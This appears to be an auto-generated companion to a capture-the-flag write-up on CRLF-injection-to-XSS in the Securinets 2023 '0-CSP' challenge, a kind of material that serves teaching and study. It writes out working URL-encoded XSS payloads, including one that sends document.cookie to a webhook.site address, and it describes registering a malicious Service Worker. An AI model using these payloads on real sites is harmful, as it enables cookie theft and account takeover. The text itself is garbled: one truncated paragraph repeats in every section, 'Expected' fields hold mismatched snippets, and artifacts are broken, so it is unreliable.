# Imported HTML

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-450D8B71D05B338C`
> Repository: siunam321/CTF-Writeups
> Original path: Securinets-CTF-Quals-2023/Web-Exploitation/0-CSP/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Securinets-CTF-Quals-2023/Web-Exploitation/0-CSP/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** Securinets CTF Quals 2023
**Difficulty:** 

## Description

So, maybe we can inject arbitrary response header via Auth-Token- ? This is because userid is controlled by us: After fumbling around, we can do that via CRLF (Carriage Return (\r, %0d in URL encoding), Line Feed (\n, %0a in URL encoding), aka a new line character) injection: But... What can we do with CRLF injection?? If you learned a little bit HTTP request smuggling, you'll know that by providing 2 CRLFs, you'll end the response header. After that, you can provide the actual response data: Ah ha! Now we can overwrite the token's value, so that it'll contain our evil XSS payload! Note: I messed up with the JSON data, it should be {"token":" "} XD However, it still contains the real user to

## Concept

So, maybe we can inject arbitrary response header via Auth-Token- ? This is because userid is controlled by us: After fumbling around, we can do that via CRLF (Carriage Return (\r, %0d in URL encoding), Line Feed (\n, %0a in URL encoding), aka a new line character) injection: But... What can we do with CRLF injection?? If you learned a little bit HTTP request smuggling, you'll know that by providing 2 CRLFs, you'll end the response header. After that, you can provide the actual response data: Ah ha! Now we can overwrite the token's value, so that it'll contain our evil XSS payload! Note: I messed up with the JSON data, it should be {"token":" "} XD However, it still contains the real user to

## Objective

Reproduce the documented solution for Imported HTML and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploitation
- Exploitation (command 2)
- Exploitation (command 3)
- After the CTF ended

## Tools

burpsuite, python, file

## Phases

### exploitation: Exploitation

So, maybe we can inject arbitrary response header via Auth-Token- ? This is because userid is controlled by us: After fumbling around, we can do that via CRLF (Carriage Return (\r, %0d in URL encoding), Line Feed (\n, %0a in URL encoding), aka a new line character) injection: But... What can we do with CRLF injection?? If you learned a little bit HTTP request smuggling, you'll know that by providing 2 CRLFs, you'll end the response header. After that, you can provide the actual response data: Ah

```bash
/GetToken?userid=overwriteUserid%3a%20foobar%0d%0aContent-Length%3a%2061%0d%0a%0d%0a%7b%22token%22%3a%22%3cimg%20src%3derrorpls%20onerror%3dalert(document.domain)%3e%22%7d
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/Securinets-CTF-Quals-2023/Web-Exploitation/0-CSP)-[2023.08.07|12:23:23(HKT)]
└> python3
[...]
>>> xssPayload = '''{"token", "

>> len(xssPayload)
61
...
[...]

[...]
...
const params = new URLSearchParams(self.location.search)
const userId = params.get("user")
const serverURL = `https://testnos.e-health.software/GetToken?userid=${userId}`;
async function getToken() {
 const myHeaders = new Headers();
 myHeaders.append('Content-Type', 'application/json');

 const myRequest = new Request(serverURL, {
 method: 'GET',
 headers: myHeaders,
 });

 try {
 const response = await fetch(myRequest);

 if (!response.ok) {
 throw new Error('Network response was not ok');
 }
 const responseFromCache = await caches.match(myRequest);

 if (responseFromCache) {
 const data = await responseFromCache.json();
 return data.token;
 }
 putInCache(myRequest, response.clone())
 const data = await response.json();
 return data.token;
 } catch (error) {
 console.error('Error fetching token:', error.message);
 return null;
 }
}
[...]
const cacheFirst = async ({ request, preloadResponsePromise, fallbackUrl }) => {
 if ((request.url.indexOf(

### exploitation: Exploitation (command 2)

So, maybe we can inject arbitrary response header via Auth-Token- ? This is because userid is controlled by us: After fumbling around, we can do that via CRLF (Carriage Return (\r, %0d in URL encoding), Line Feed (\n, %0a in URL encoding), aka a new line character) injection: But... What can we do with CRLF injection?? If you learned a little bit HTTP request smuggling, you'll know that by providing 2 CRLFs, you'll end the response header. After that, you can provide the actual response data: Ah

Documented artifact:
/?user=overwriteUserid%253a%2520foobar%250d%250aContent-Length%253a%252061%250d%250a%250d%250a%257b%2522token%2522%253a%2522%253cimg%2520src%253derrorpls%2520onerror%253dalert(document.domain)%253e%2522%257d

**Expected:** ┌[siunam♥Mercury]-(~/ctf/Securinets-CTF-Quals-2023/Web-Exploitation/0-CSP)-[2023.08.07|12:23:23(HKT)]
└> python3
[...]
>>> xssPayload = '''{"token", "

>> len(xssPayload)
61
...
[...]

[...]
...
const params = new URLSearchParams(self.location.search)
const userId = params.get("user")
const serverURL = `https://testnos.e-health.software/GetToken?userid=${userId}`;
async function getToken() {
 const myHeaders = new Headers();
 myHeaders.append('Content-Type', 'application/json');

 const myRequest = new Request(serverURL, {
 method: 'GET',
 headers: myHeaders,
 });

 try {
 const response = await fetch(myRequest);

 if (!response.ok) {
 throw new Error('Network response was not ok');
 }
 const responseFromCache = await caches.match(myRequest);

 if (responseFromCache) {
 const data = await responseFromCache.json();
 return data.token;
 }
 putInCache(myRequest, response.clone())
 const data = await response.json();
 return data.token;
 } catch (error) {
 console.error('Error fetching token:', error.message);
 return null;
 }
}
[...]
const cacheFirst = async ({ request, preloadResponsePromise, fallbackUrl }) => {
 if ((request.url.indexOf(

### exploitation: Exploitation (command 3)

So, maybe we can inject arbitrary response header via Auth-Token- ? This is because userid is controlled by us: After fumbling around, we can do that via CRLF (Carriage Return (\r, %0d in URL encoding), Line Feed (\n, %0a in URL encoding), aka a new line character) injection: But... What can we do with CRLF injection?? If you learned a little bit HTTP request smuggling, you'll know that by providing 2 CRLFs, you'll end the response header. After that, you can provide the actual response data: Ah

Documented artifact:
/?user=overwriteUserid%25253a%252520foobar%25250d%25250aContent-Length%25253a%25252061%25250d%25250a%25250d%25250a%25257b%252522token%252522%25253a%252522%25253cimg%252520src%25253derrorpls%252520onerror%25253dalert(document.domain)%25253e%252522%25257d

**Expected:** ┌[siunam♥Mercury]-(~/ctf/Securinets-CTF-Quals-2023/Web-Exploitation/0-CSP)-[2023.08.07|12:23:23(HKT)]
└> python3
[...]
>>> xssPayload = '''{"token", "

>> len(xssPayload)
61
...
[...]

[...]
...
const params = new URLSearchParams(self.location.search)
const userId = params.get("user")
const serverURL = `https://testnos.e-health.software/GetToken?userid=${userId}`;
async function getToken() {
 const myHeaders = new Headers();
 myHeaders.append('Content-Type', 'application/json');

 const myRequest = new Request(serverURL, {
 method: 'GET',
 headers: myHeaders,
 });

 try {
 const response = await fetch(myRequest);

 if (!response.ok) {
 throw new Error('Network response was not ok');
 }
 const responseFromCache = await caches.match(myRequest);

 if (responseFromCache) {
 const data = await responseFromCache.json();
 return data.token;
 }
 putInCache(myRequest, response.clone())
 const data = await response.json();
 return data.token;
 } catch (error) {
 console.error('Error fetching token:', error.message);
 return null;
 }
}
[...]
const cacheFirst = async ({ request, preloadResponsePromise, fallbackUrl }) => {
 if ((request.url.indexOf(

### analysis: After the CTF ended

So, after some resting, I found that we can just test the payload by sending the registration XSS payload to the bot. So, our exploitation processes will be: 1. Send a link that contains our XSS payload in / via user GET parameter, this will register the Service Worker 2. Send a link to /helloworld route Since Service Worker will running at the background, it doesn't care if the page is closed, our evil registered Service Worker will still stay there! It's worth noting that if the XSS payload is

Documented artifact:
{"token":"

"}

**Expected:** overwriteUserid%25253a%252520foobar%25250d%25250aContent-Length%25253a%252520136%25250d%25250a%25250d%25250a%25257b%252522token%252522%25253a%252522%25253cimg%252520src%25253derrorpls%252520onerror%25253dlocation.href%25253d'%25252f%25252fwebhook.site%25252f26e56a2a-016e-454e-87f6-4080f4c6f444%25253fflag%25253d'.concat(document.cookie)%25253e%252522%25257d
...
https://escape.nzeros.me/helloworld

### analysis: After the CTF ended (command 2)

So, after some resting, I found that we can just test the payload by sending the registration XSS payload to the bot. So, our exploitation processes will be: 1. Send a link that contains our XSS payload in / via user GET parameter, this will register the Service Worker 2. Send a link to /helloworld route Since Service Worker will running at the background, it doesn't care if the page is closed, our evil registered Service Worker will still stay there! It's worth noting that if the XSS payload is

Documented artifact:
{"token":"

"}

**Expected:** overwriteUserid%25253a%252520foobar%25250d%25250aContent-Length%25253a%252520136%25250d%25250a%25250d%25250a%25257b%252522token%252522%25253a%252522%25253cimg%252520src%25253derrorpls%252520onerror%25253dlocation.href%25253d'%25252f%25252fwebhook.site%25252f26e56a2a-016e-454e-87f6-4080f4c6f444%25253fflag%25253d'.concat(document.cookie)%25253e%252522%25257d
...
https://escape.nzeros.me/helloworld

### analysis: After the CTF ended (command 3)

So, after some resting, I found that we can just test the payload by sending the registration XSS payload to the bot. So, our exploitation processes will be: 1. Send a link that contains our XSS payload in / via user GET parameter, this will register the Service Worker 2. Send a link to /helloworld route Since Service Worker will running at the background, it doesn't care if the page is closed, our evil registered Service Worker will still stay there! It's worth noting that if the XSS payload is

Documented artifact:
{"token":"

"}

**Expected:** overwriteUserid%25253a%252520foobar%25250d%25250aContent-Length%25253a%252520136%25250d%25250a%25250d%25250a%25257b%252522token%252522%25253a%252522%25253cimg%252520src%25253derrorpls%252520onerror%25253dlocation.href%25253d'%25252f%25252fwebhook.site%25252f26e56a2a-016e-454e-87f6-4080f4c6f444%25253fflag%25253d'.concat(document.cookie)%25253e%252522%25257d
...
https://escape.nzeros.me/helloworld

### analysis: Update

Update: I figured out if you injected the Content-Length response header, it'll actually excepted to wait for more bytes, that explains why there's a weird response time.* If you pay attention to the injected JSON XSS payload, you'll see the original Content-Length response header: Currently it's 149. What if I add more characters? It's still 149!! That being said, the Content-Length response header's value is fixed! Hence, the final payload will be: No more weird response time! Profit: Flag: Se

Documented artifact:
overwriteUserid: foobar\r\n
\r\n
{"token":"

aaaaaaaaaaaaa"}

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Securinets-CTF-Quals-2023/Web-Exploitation/0-CSP/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Securinets-CTF-Quals-2023/Web-Exploitation/0-CSP/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
